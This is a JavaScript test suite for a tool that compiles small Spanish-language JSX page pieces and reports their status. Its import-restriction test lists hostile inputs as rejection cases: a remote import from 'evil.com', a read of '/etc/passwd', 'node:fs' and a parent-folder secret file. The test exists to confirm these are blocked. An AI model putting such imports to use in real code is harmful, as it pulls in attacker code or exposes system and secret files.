import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import vm from "node:vm";
import { compileAll, compilePiece, simpleSigns } from "./compile-pieces.mjs";

const scratch = () => { const root = fs.mkdtempSync(path.join(os.tmpdir(), "piezas-")); fs.mkdirSync(path.join(root, "casa/piezas"), { recursive: true }); return { root, write: (name, text) => { fs.writeFileSync(path.join(root, "casa", name), text); return path.join(root, "casa", name); } }; };

test("the example pieces compile, stay light and explain when to use them", async () => {
  const folder = "chatgpt-gratis/piezas", guide = fs.readFileSync("chatgpt-gratis/PIEZAS.md", "utf8") + fs.readFileSync("chatgpt-gratis/LIBRERIAS.md", "utf8");
  for (const file of fs.readdirSync(folder)) {
    const source = fs.readFileSync(path.join(folder, file), "utf8"), { code, error } = await compilePiece(path.join(folder, file));
    assert.equal(error, undefined, file);
    assert.ok(source.length < 9000 && source.includes("SÍ:") && source.includes("NO:") && source.includes("aria-live") && source.includes(":focus-visible") && source.includes('reducedMotion="user"'), file);
    assert.ok(guide.includes(`(piezas/${file})`), file);
    if (file !== "agenda.jsx") assert.deepEqual(simpleSigns(source), [], file); // a calendar is its own drawing
    assert.ok(code.includes("Jason Miller") && code.includes("Motion (motion.dev)") && code.includes("Permission is hereby granted"));
    new vm.Script(code); // a plain script: no import or export left
  }
});

test("only known packages and files of the same folder can be imported", async () => {
  const { root, write } = scratch(), make = (line, name = "x.jsx") => compilePiece(write("piezas/" + name, line + "\nexport default function X() { return <p>hola</p>; }"));
  write("secreto.js", "export default 1"); write("piezas/Dato.jsx", "export const d = 1;");
  assert.equal((await make('import { d } from "./Dato.jsx"; import { useState } from "react"; import clsx from "clsx"; console.log(d, clsx, useState);')).error, undefined);
  for (const bad of ['import "lodash";', 'import "node:fs";', 'import s from "../secreto.js"; console.log(s);', 'import "https://evil.com/x.js";', 'import "/etc/passwd";']) assert.ok((await make(bad)).error, bad);
  assert.match((await make("const a = ;")).error, /línea 1/);
  assert.match((await make("", "Mala Pieza.jsx")).error, /minúsculas/);
  fs.rmSync(root, { recursive: true });
});

test("the result says what is ready and what the page still lacks", async () => {
  const { root, write } = scratch(), result = () => fs.readFileSync(path.join(root, "casa/piezas/resultado.md"), "utf8");
  write("piezas/uno.jsx", "export default function Uno() { return <p>1</p>; }"); write("piezas/Parte.jsx", "export const p = 1;"); write("index.html", "<p>");
  assert.equal((await compileAll(root)).length, 1);
  assert.match(result(), /OK uno\.jsx.*FALTA en la página/);
  write("index.html", '<div data-pieza="uno"></div><script src="piezas/uno.js" defer></script>');
  await compileAll(root);
  assert.doesNotMatch(result(), /FALTA/);
  write("piezas/uno.jsx", "export const roto = 1;");
  await compileAll(root);
  assert.match(result(), /FALLO uno\.jsx/);
  assert.ok(!fs.existsSync(path.join(root, "casa/piezas/uno.js")), "an old version must not hide the failure");
  fs.rmSync(root, { recursive: true });
});

test("a working form is told why it is still simple", () => {
  const form = `<div><h3><span>01</span> Animal</h3><button>Perro</button></div>; const CSS = ".a{font-size:.75rem;letter-spacing:.09em;text-transform:uppercase}.b{border-left:4px solid red}"`;
  assert.equal(simpleSigns(form).length, 5);
  assert.match(simpleSigns("<svg><path d='M0 0'/></svg>").join(), /adorno/);
});
